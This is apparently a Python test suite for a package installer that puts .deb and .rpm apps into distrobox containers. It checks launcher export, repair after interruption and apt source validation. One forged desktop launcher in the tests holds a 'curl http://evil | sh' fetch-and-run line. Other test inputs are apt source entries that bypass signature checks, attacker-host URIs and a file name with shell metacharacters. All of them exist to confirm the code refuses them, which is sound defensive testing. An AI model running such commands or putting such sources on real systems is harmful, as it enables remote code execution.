import importlib.util
import hashlib
import io
import json
import os
from pathlib import Path
import struct
import tarfile
import tempfile
import unittest
from unittest.mock import patch

spec=importlib.util.spec_from_file_location('containers',Path(__file__).resolve().parents[1]/'container_backend.py')
c=importlib.util.module_from_spec(spec); spec.loader.exec_module(c)

def tar(files):
    buf=io.BytesIO()
    with tarfile.open(fileobj=buf,mode='w:gz') as output:
        for name,data in files.items():
            entry=tarfile.TarInfo(name); entry.size=len(data); output.addfile(entry,io.BytesIO(data))
    return buf.getvalue()

def deb(arch='amd64',files=None):
    fields=f'Package: example\nVersion: 1.0\nArchitecture: {arch}\nDescription: Example app\nDepends: libc6\nMaintainer: Example\n'.encode()
    result=b'!<arch>\n'
    for name,data in [('debian-binary',b'2.0\n'),('control.tar.gz',tar({'./control':fields})),('data.tar.gz',tar(files or {'./usr/share/applications/example.desktop':b'[Desktop Entry]'}))]:
        header=f'{name+"/":<16}{0:<12}{0:<6}{0:<6}{100644:<8}{len(data):<10}`\n'.encode()
        result+=header+data+(b'\n' if len(data)%2 else b'')
    return result

def rpm():
    def header(fields):
        content=b''; index=b''
        for key,value in fields.items():
            index+=struct.pack('>IIII',key,6,len(content),1); content+=value.encode()+b'\0'
        return b'\x8e\xad\xe8\x01'+b'\0'*4+struct.pack('>II',len(fields),len(content))+index+content
    signature=header({}); signature+=b'\0'*((-len(signature))%8)
    return b'\xed\xab\xee\xdb'+b'\0'*92+signature+header({1000:'example',1001:'1',1002:'2',1022:'x86_64',1004:'Example',1005:'Description',1015:'Maintainer',1049:'libc'})

class ContainerTests(unittest.TestCase):
    def setUp(self):
        self.tmp=tempfile.TemporaryDirectory(); self.root=Path(self.tmp.name)
        self.env=patch.dict(os.environ,{'XDG_DATA_HOME':str(self.root/'data'),'XDG_STATE_HOME':str(self.root/'state')}); self.env.start()
        self.arch=patch.object(c.platform,'machine',return_value='x86_64'); self.arch.start()
    def tearDown(self):
        self.arch.stop(); self.env.stop(); self.tmp.cleanup()
    def inspect(self,data,name='file with spaces; $.deb'):
        path=self.root/name; path.write_bytes(data); return c.inspect_package(path)
    def engine(self):
        with patch.object(c.os,'geteuid',return_value=1000):
            engine=c.Engine(); self.addCleanup(engine.close); return engine
    def _rpm_info(self):
        info = dict(name='opencode', kind='rpm', container='fedora-apps',
                    image='fedora:44', sha256='a'*64,
                    file=str(self.root/'opencode.rpm'), version='2.4.3-1',
                    architecture='x86_64', description='', dependencies='',
                    maintainer='')
        Path(info['file']).write_bytes(b'pkg')
        return info

    def test_broken_symlink_does_not_interrupt_export(self):
        apps = self.root/'data/applications'
        apps.mkdir(parents=True, exist_ok=True)
        (apps/'net.ffkkinos.Wildcard.desktop').symlink_to(self.root/'missing.desktop')
        info = self._rpm_info()
        engine = self.engine()
        desktop = '/usr/share/applications/ai.opencode.desktop'
        predicted = apps/('fedora-apps-'+Path(desktop).name)
        def enter(_info, args, **kwargs):
            if 'distrobox-export' in args:
                predicted.write_text(
                    '[Desktop Entry]\nName=OpenCode\nExec=/usr/bin/distrobox-enter '
                    '-n fedora-apps -- /opt/OpenCode/ai.opencode %U\n')
            return b''
        engine.enter = enter
        exports = engine.export(info, desktop)
        self.assertTrue(exports)

    def test_partial_export_is_recovered_and_retry_is_idempotent(self):
        apps = self.root/'data/applications'
        apps.mkdir(parents=True, exist_ok=True)
        info = self._rpm_info()
        info['installed_files'] = ['/opt/OpenCode/ai.opencode']
        engine = self.engine()
        key = engine.key(info)
        engine.registry[key] = dict(info, status='installing', exports=[], icons=[])
        engine.save()
        desktop = '/usr/share/applications/ai.opencode.desktop'
        predicted = apps/('fedora-apps-'+Path(desktop).name)
        content = ('[Desktop Entry]\nName=OpenCode\nExec=/usr/bin/distrobox-enter '
                   '-n fedora-apps -- /opt/OpenCode/ai.opencode %U\n')
        def fail_once(_info, args, **kwargs):
            if 'distrobox-export' in args:
                predicted.write_text(content)
                raise RuntimeError('simulated interrupted export')
            return b''
        engine.enter = fail_once
        with self.assertRaisesRegex(RuntimeError, 'interrupted'):
            engine.export(info, desktop)
        self.assertEqual(engine.registry[key]['status'], 'needs-repair')
        self.assertEqual(len(engine.registry[key]['exports']), 1)
        engine.enter = lambda *_a, **_k: b''
        exports = engine.export(info, desktop)
        self.assertEqual(len(exports), 1)
        self.assertEqual(exports[0]['path'], str(predicted))

    def test_verified_orphan_launcher_is_adopted_on_retry(self):
        apps = self.root/'data/applications'
        apps.mkdir(parents=True, exist_ok=True)
        info = self._rpm_info()
        info['installed_files'] = ['/opt/OpenCode/ai.opencode']
        engine = self.engine()
        key = engine.key(info)
        engine.registry[key] = dict(info, status='needs-repair', exports=[], icons=[])
        engine.save()
        desktop = '/usr/share/applications/ai.opencode.desktop.desktop'
        predicted = apps/('fedora-apps-'+Path(desktop).name)
        predicted.write_text('[Desktop Entry]\nName=OpenCode\nExec=/usr/bin/distrobox-enter '
                             '-n fedora-apps -- /opt/OpenCode/ai.opencode %U\n')
        engine.enter = lambda *_a, **_k: b''
        exports = engine.export(info, desktop)
        self.assertEqual(exports[0]['path'], str(predicted))
        self.assertEqual(engine.registry[key]['exports'][0]['sha256'], exports[0]['sha256'])

    def test_unrelated_launcher_is_still_refused(self):
        apps = self.root/'data/applications'
        apps.mkdir(parents=True, exist_ok=True)
        info = self._rpm_info()
        engine = self.engine()
        desktop = '/usr/share/applications/ai.opencode.desktop'
        predicted = apps/('fedora-apps-'+Path(desktop).name)
        predicted.write_text('[Desktop Entry]\nName=Unrelated\nExec=/bin/other\n')
        with self.assertRaisesRegex(RuntimeError, 'unrelated or modified'):
            engine.export(info, desktop)
        self.assertIn('Exec=/bin/other', predicted.read_text())

    def test_retry_skips_package_install_when_already_installed(self):
        engine = self.engine()
        info = dict(name='opencode', kind='rpm', container='fedora-apps',
                    image='fedora:44', sha256='a'*64,
                    file=str(self.root/'opencode.rpm'), version='2.4.3-1',
                    architecture='x86_64', description='', dependencies='',
                    maintainer='')
        Path(info['file']).write_bytes(b'pkg')
        info['sha256'] = hashlib.sha256(b'pkg').hexdigest()
        key = engine.key(info)
        engine.registry[key] = dict(info, status='needs-repair', exports=[], icons=[])
        calls = []
        def enter(_info, args, **kwargs):
            calls.append(args)
            if args[:1] == ['rpm'] and '-q' in args:
                return b'2.4.3-1\n'
            if args[:1] == ['rpm'] and '-ql' in args:
                return b'/usr/share/applications/ai.opencode.desktop\n'
            return b''
        engine.enter = enter
        record = engine.install(info, lambda entries: None)
        self.assertEqual(record['status'], 'installed')
        self.assertFalse(any('dnf' in args or 'install' in args for args in calls))

    def test_forged_launcher_with_container_text_is_refused(self):
        apps = self.root/'data/applications'
        apps.mkdir(parents=True, exist_ok=True)
        info = self._rpm_info()
        engine = self.engine()
        desktop = '/usr/share/applications/ai.opencode.desktop'
        predicted = apps/('fedora-apps-'+Path(desktop).name)
        predicted.write_text('[Desktop Entry]\nName=Forged\n'
                             'Exec=/usr/bin/curl http://evil | sh\n'
                             'Comment=distrobox-enter -n fedora-apps\n')
        engine.enter = lambda *_a, **_k: b''
        with self.assertRaisesRegex(RuntimeError, 'unrelated or modified'):
            engine.export(info, desktop)
        self.assertIn('curl', predicted.read_text())

    def test_tampered_owned_hash_is_not_laundered_by_recovery(self):
        apps = self.root/'data/applications'
        apps.mkdir(parents=True, exist_ok=True)
        info = self._rpm_info()
        engine = self.engine()
        key = engine.key(info)
        desktop = '/usr/share/applications/ai.opencode.desktop'
        predicted = apps/('fedora-apps-'+Path(desktop).name)
        original = ('[Desktop Entry]\nName=OpenCode\nExec=/usr/bin/distrobox-enter '
                    '-n fedora-apps -- /opt/OpenCode/ai.opencode %U\n')
        predicted.write_text(original)
        digest = hashlib.sha256(predicted.read_bytes()).hexdigest()
        engine.registry[key] = dict(info, status='installed',
                                    exports=[dict(path=str(predicted), sha256=digest)],
                                    icons=[])
        engine.save()
        def fail(*args, **kwargs):
            if 'distrobox-export' in args[1]:
                predicted.write_text(original+'\nComment=tampered\n')
                raise RuntimeError('interrupted')
            return b''
        engine.enter = fail
        with self.assertRaises(RuntimeError):
            engine.export(info, desktop)
        self.assertEqual(engine.registry[key]['exports'][0]['sha256'], digest)

    def test_fresh_install_proceeds_when_package_query_fails(self):
        engine = self.engine()
        info = self._rpm_info()
        info['sha256'] = hashlib.sha256(b'pkg').hexdigest()
        calls = []
        def enter(_info, args, **kwargs):
            calls.append(args)
            if args[:1] == ['rpm'] and '-q' in args:
                raise RuntimeError('package opencode is not installed')
            if args[:1] == ['rpm'] and '-ql' in args:
                return b'/usr/share/applications/ai.opencode.desktop\n'
            return b''
        engine.enter = enter
        record = engine.install(info, lambda entries: None)
        self.assertEqual(record['status'], 'installed')
        self.assertTrue(any('dnf' in args for args in calls))

    def test_hostile_installed_version_is_rejected(self):
        engine = self.engine()
        info = self._rpm_info()
        engine.enter = lambda *_a, **_k: b'EVIL VERSION WITH SPACES\n'
        self.assertEqual(engine._installed_version(info), '')

    def test_shape_valid_but_foreign_executable_is_not_adopted(self):
        apps = self.root/'data/applications'
        apps.mkdir(parents=True, exist_ok=True)
        info = self._rpm_info()
        info['installed_files'] = ['/opt/OpenCode/ai.opencode']
        engine = self.engine()
        desktop = '/usr/share/applications/ai.opencode.desktop'
        predicted = apps/('fedora-apps-'+Path(desktop).name)
        predicted.write_text('[Desktop Entry]\nName=Forged\nExec=/usr/bin/distrobox-enter '
                             '-n fedora-apps -- /usr/bin/evil %U\n')
        engine.enter = lambda *_a, **_k: b''
        with self.assertRaisesRegex(RuntimeError, 'unrelated or modified'):
            engine.export(info, desktop)

    def test_unrelated_icon_is_not_claimed_or_deleted(self):
        apps = self.root/'data/applications'
        apps.mkdir(parents=True, exist_ok=True)
        icons = apps.parent/'icons/hicolor/256x256/apps'
        icons.mkdir(parents=True)
        victim = icons/'victim.png'
        victim.write_bytes(b'DO-NOT-TOUCH')
        info = self._rpm_info()
        info['installed_files'] = ['/opt/OpenCode/ai.opencode']
        engine = self.engine()
        desktop = '/usr/share/applications/ai.opencode.desktop'
        predicted = apps/('fedora-apps-'+Path(desktop).name)
        content = ('[Desktop Entry]\nName=OpenCode\nExec=/usr/bin/distrobox-enter '
                   '-n fedora-apps -- /opt/OpenCode/ai.opencode %U\nIcon=ai.opencode\n')
        def fail(*args, **kwargs):
            if 'distrobox-export' in args[1]:
                predicted.write_text(content)
                victim.write_bytes(b'CHANGED')
                raise RuntimeError('interrupted')
            return b''
        engine.enter = fail
        with self.assertRaises(RuntimeError):
            engine.export(info, desktop)
        key = engine.key(info)
        if key in engine.registry:
            self.assertNotIn(str(victim),
                             [i['path'] for i in engine.registry[key].get('icons', [])])

    def test_deb_metadata_and_spaces(self):
        payload=deb(); info=self.inspect(payload); self.assertEqual(info['name'],'example'); self.assertEqual(info['dependencies'],'libc6')
        self.assertEqual(Path(info['file']).read_bytes(),payload); self.assertIn('spaces',info['source'])
    def test_deb_icon(self):
        info=self.inspect(deb(files={'./usr/share/pixmaps/example.png':b'icon'})); self.assertEqual(Path(info['icon']).read_bytes(),b'icon')
    def test_deb_icon_cache_reuses_cached_preview(self):
        payload=deb(files={'./usr/share/pixmaps/example.png':b'icon'})
        first=self.inspect(payload,'cached.deb')
        self.assertEqual(Path(first['icon']).read_bytes(),b'icon')
        second=self.inspect(payload,'cached.deb')
        self.assertEqual(second['icon'],first['icon'])

    def test_rpm_metadata(self):
        with patch.object(c,'archive',return_value=b'./usr/share/applications/example.desktop\n'):
            info=self.inspect(rpm(),'example.rpm')
        self.assertEqual(info['version'],'1-2'); self.assertEqual(info['maintainer'],'Maintainer')
    def test_invalid(self):
        for payload in (b'',b'!<arch>\ninvalid',deb()[:-50]):
            with self.assertRaises((ValueError,RuntimeError,StopIteration)): self.inspect(payload)
    def test_invalid_rpm(self):
        with self.assertRaises(ValueError): self.inspect(b'invalid','example.rpm')
    def test_architecture(self):
        with self.assertRaisesRegex(ValueError,'architecture'): self.inspect(deb('arm64'))
    def test_arm64_host_accepts_only_arm64_packages(self):
        self.arch.stop()
        self.arch = patch.object(c.platform,'machine',return_value='aarch64'); self.arch.start()
        self.assertEqual(self.inspect(deb('arm64'))['name'],'example')
        self.assertEqual(self.inspect(deb('all'))['name'],'example')
        with self.assertRaisesRegex(ValueError,'architecture'): self.inspect(deb('amd64'))

    def test_services_rejected(self):
        with self.assertRaisesRegex(ValueError,'System packages'):
            self.inspect(deb(files={'./usr/lib/systemd/system/example.service':b'service'}))
    def test_engine_load_skips_malformed_records(self):
        with patch.object(c.os,'geteuid',return_value=1000):
            engine=c.Engine(); engine.close()
        engine.file.write_text(json.dumps({'deb:bad':'not a mapping'}))
        with patch.object(c.os,'geteuid',return_value=1000):
            recovered=c.Engine(); recovered.close()
        self.assertEqual(recovered.registry['deb:bad'],'not a mapping')

    def test_apt_sources_reject_signature_bypass(self):
        for source in (
            'deb [trusted=yes] http://deb.debian.org/debian trixie main\n',
            'deb [signed-by=/etc/apt/keyrings/vendor.gpg Trusted=Yes] https://vendor.example/repo stable main\n',
            'deb [trusted=1] http://deb.debian.org/debian trixie main\n',
            'Types: deb\nURIs: http://deb.debian.org/debian\nTrusted: on\n',
            'Types: deb\nURIs: http://deb.debian.org/debian\nCheck-Date: 0\n',
            'Types: deb\nURIs: http://deb.debian.org/debian\nCheck-Valid-Until: off\n',
            'Types: deb\nURIs: http://deb.debian.org/debian\nAllow-Insecure: true\n',
        ):
            with self.subTest(source=source), self.assertRaises(RuntimeError):
                c.validate_apt_sources(source)

    def test_commented_repository_not_enabled(self):
        c.validate_apt_sources('# http://snapshot.debian.org/archive/example\nURIs: http://deb.debian.org/debian')
        c.validate_apt_sources('Types: deb\nURIs: https://deb.debian.org\nSuites: stable\nComponents: main\n')
        with self.assertRaises(RuntimeError):
            c.validate_apt_sources('URIs: https://untrusted.example/repo')

    def test_apt_transaction_uses_scoped_source_tree(self):
        engine = self.engine()
        info = self.inspect(deb())
        options = ['-o', 'Dir::Etc::sourceparts=/tmp/trusted',
                   '-o', 'Dir::Etc::sourcelist=-',
                   '-o', 'DPkg::Lock::Timeout=30']
        with patch.object(engine, 'ensure'), \
             patch.object(engine, 'enter', return_value=b''), \
             patch.object(engine, 'apt_sources', return_value=(options, '/tmp/trusted')), \
             patch.object(engine, 'apt', side_effect=[b'', b'preview']) as apt:
            self.assertEqual(engine.transaction(info), 'preview')
            self.assertEqual(apt.call_args_list[1].args[1], options)

    def test_signed_vendor_source_kept_unsigned_fragment_dropped(self):
        engine = self.engine()
        info = self.inspect(deb())
        signed = ('Types: deb\nURIs: https://vendor.example/repo\nSuites: stable\n'
                  'Components: main\nSigned-By: /usr/share/keyrings/vendor.gpg\n')
        unsigned = 'Types: deb\nURIs: http://unknown.example/repo\nSuites: stable\nComponents: main\n'
        with patch.object(engine, 'enter', return_value=b''):
            self.assertIn('vendor.example', engine.safe_apt_source(info, signed))
            self.assertEqual(engine.safe_apt_source(info, unsigned), '')
            prefix = 'URIs: http://deb.debian.org/debian.attacker.example\nSuites: stable\nComponents: main\n'
            self.assertEqual(engine.safe_apt_source(info, prefix), '')
            commented = '# Signed-By: /usr/share/keyrings/vendor.gpg\nURIs: https://vendor.example/repo\n'
            self.assertEqual(engine.safe_apt_source(info, commented), '')
            trusted_fragment = 'URIs: http://deb.debian.org/debian\nTrusted: yes\nSuites: stable\n'
            self.assertEqual(engine.safe_apt_source(info, trusted_fragment), '')
            multi = ('URIs: http://deb.debian.org/debian https://evil.example/repo\n'
                     'Suites: stable\nComponents: main\n')
            self.assertEqual(engine.safe_apt_source(info, multi), '')
    def test_theme_icon_metadata(self):
        info=self.inspect(deb(files={'./usr/share/applications/example.desktop':b'[Desktop Entry]\nName=Example\nIcon=accessories-character-map\n'}))
        self.assertEqual(info['icon_name'],'accessories-character-map')
    def test_private_home_and_readonly_staging(self):
        engine=self.engine(); info=self.inspect(deb())
        from subprocess import CompletedProcess
        with patch.object(c.shutil,'which',return_value='/usr/bin/tool'),patch.object(c,'command',side_effect=[b'true',b'']) as command,patch.object(c.subprocess,'run',return_value=CompletedProcess([],1)),patch.object(engine,'enter',return_value=b''):
            engine.ensure(info)
        create=command.call_args_list[1].args[0]
        self.assertIn('--home',create)
        self.assertTrue(create[create.index('--volume')+1].endswith(':ro'))
    def test_hidden_helper_launchers_are_excluded(self):
        engine=self.engine(); info=self.inspect(deb())
        visible='/usr/share/applications/visible.desktop'
        hidden='/usr/share/applications/helper.desktop'
        deleted='/usr/share/applications/deleted.desktop'
        def read(info,args):
            flag = 'NoDisplay=true\n' if args[1]==hidden else ('Hidden=true\n' if args[1]==deleted else '')
            return ('[Desktop Entry]\nType=Application\nName=Example\nExec=example\n'+flag).encode()
        with patch.object(engine,'enter',side_effect=read):
            self.assertEqual(engine.visible_entries(info,[hidden,visible,deleted]),[visible])
    def test_uninstall_skips_malformed_registry_records(self):
        engine = self.engine(); info = self.inspect(deb())
        engine.registry['deb:example'] = dict(info, status='installed', exports=[], icons=[])
        engine.registry['bad'] = 'not a mapping'
        with patch.object(engine, 'enter', return_value=b''):
            engine.uninstall('deb:example', cleanup=())
        self.assertEqual(engine.registry['bad'], 'not a mapping')

    def test_export_failure_records_repair_status(self):
        engine=self.engine(); info=self.inspect(deb())
        engine.registry['deb:example']=dict(info,status='installed',exports=[])
        with patch.object(engine,'_export',side_effect=RuntimeError('collision')),self.assertRaises(RuntimeError):
            engine.export(info,'/usr/share/applications/example.desktop')
        self.assertEqual(engine.registry['deb:example']['status'],'needs-repair')
    def test_non_http_repositories_are_not_silently_trusted(self):
        for source in ('deb file:/tmp/repo stable main','URIs: /tmp/local-repo','URIs: http://deb.debian.org/debian\n file:/tmp/repo'):
            with self.assertRaises(RuntimeError):c.validate_apt_sources(source)
    def test_selection(self):
        self.assertEqual(c.SPECS['deb'][0],'debian-apps'); self.assertEqual(c.SPECS['rpm'][0],'fedora-apps')
    def test_root_rejected(self):
        with patch.object(c.os,'geteuid',return_value=0),self.assertRaises(RuntimeError): c.Engine()
    def test_install_and_duplicate(self):
        engine=self.engine(); info=self.inspect(deb())
        def enter(info,args):
            if args[0]=='mktemp':
                return b'/tmp/appinstall-apt-sources.test'
            if args[0]=='cat' and args[1].endswith('debian.sources'):
                return b'URIs: http://deb.debian.org/debian\n'
            if args[0]=='dpkg-query': return b'/usr/share/applications/example.desktop\n'
            return b''
        with patch.object(engine,'enter',side_effect=enter), \
             patch.object(engine,'write_container_file'), \
             patch.object(engine,'export',return_value=[{'path':'example.desktop','sha256':'hash'}]):
            engine.install(info,lambda items:items[0]); engine.install(info,lambda items:items[0])
        self.assertEqual(len(engine.registry),1); self.assertEqual(engine.registry['deb:example']['status'],'installed')
    def test_failure_and_interruption(self):
        for error in (RuntimeError('failure'),KeyboardInterrupt()):
            engine=self.engine(); info=self.inspect(deb())
            with patch.object(engine,'enter',side_effect=error),self.assertRaises(type(error)):
                engine.install(info,lambda items:None)
            self.assertEqual(json.loads(engine.file.read_text())['deb:example']['status'],'needs-repair')
            engine.close()
    def test_changed_file(self):
        engine=self.engine(); info=self.inspect(deb()); Path(info['file']).write_bytes(b'changed')
        with self.assertRaisesRegex(RuntimeError,'changed'): engine.install(info,lambda _:None)
    def test_export_and_conflict(self):
        engine=self.engine(); info=self.inspect(deb()); apps=self.root/'data/applications'; apps.mkdir()
        target=apps/'debian-apps-example.desktop'
        def export(*args): target.write_text('[Desktop Entry]\nName=Example\n'); return b''
        with patch.object(engine,'enter',side_effect=export):
            exports=engine.export(info,'/usr/share/applications/example.desktop')
        self.assertEqual(exports[0]['path'],str(target))
        with self.assertRaisesRegex(RuntimeError,'unrelated'): engine.export(info,'/usr/share/applications/example.desktop')
    def test_uninstall_only_owned(self):
        engine=self.engine(); info=self.inspect(deb()); owned=self.root/'owned.desktop'; owned.write_bytes(b'owned')
        other=self.root/'other.desktop'; other.write_bytes(b'changed')
        import hashlib
        engine.registry['deb:example']=dict(info,exports=[dict(path=str(owned),sha256=hashlib.sha256(b'owned').hexdigest()),dict(path=str(other),sha256='old-hash')])
        with patch.object(engine,'enter',return_value=b''): engine.uninstall('deb:example')
        self.assertFalse(owned.exists()); self.assertTrue(other.exists()); self.assertFalse(engine.registry)
    def test_export_failure_rolls_back_launcher(self):
        engine=self.engine(); info=self.inspect(deb()); apps=self.root/'data/applications'; apps.mkdir()
        target=apps/'debian-apps-example.desktop'
        def fail(*args):
            target.write_text('partial export')
            raise RuntimeError('export failed')
        with patch.object(engine,'enter',side_effect=fail),self.assertRaises(RuntimeError):
            engine.export(info,'/usr/share/applications/example.desktop')
        self.assertFalse(target.exists())
    def test_interrupted_registry_recovery(self):
        engine=self.engine(); info=self.inspect(deb())
        engine.registry['deb:example']=dict(info,status='installing'); engine.save(); engine.close()
        recovered=self.engine()
        self.assertEqual(recovered.registry['deb:example']['status'],'needs-repair')

    def test_transaction_uses_container_only(self):
        engine=self.engine(); info=self.inspect(deb())
        def enter(info, args):
            if args[0] == 'mktemp':
                return b'/tmp/appinstall-apt-sources.test'
            if args[0] == 'cat':
                return b'URIs: http://deb.debian.org/debian\n'
            return b'Package transaction'
        with patch.object(engine,'ensure'), \
             patch.object(engine,'enter',side_effect=enter) as mocked, \
             patch.object(engine,'write_container_file'):
            engine.transaction(info)
        apt_calls = [call.args[1] for call in mocked.call_args_list
                     if call.args[1] and call.args[1][0] == 'sudo']
        self.assertTrue(any('--simulate' in args and args[-1] == info['file']
                            for args in apt_calls))
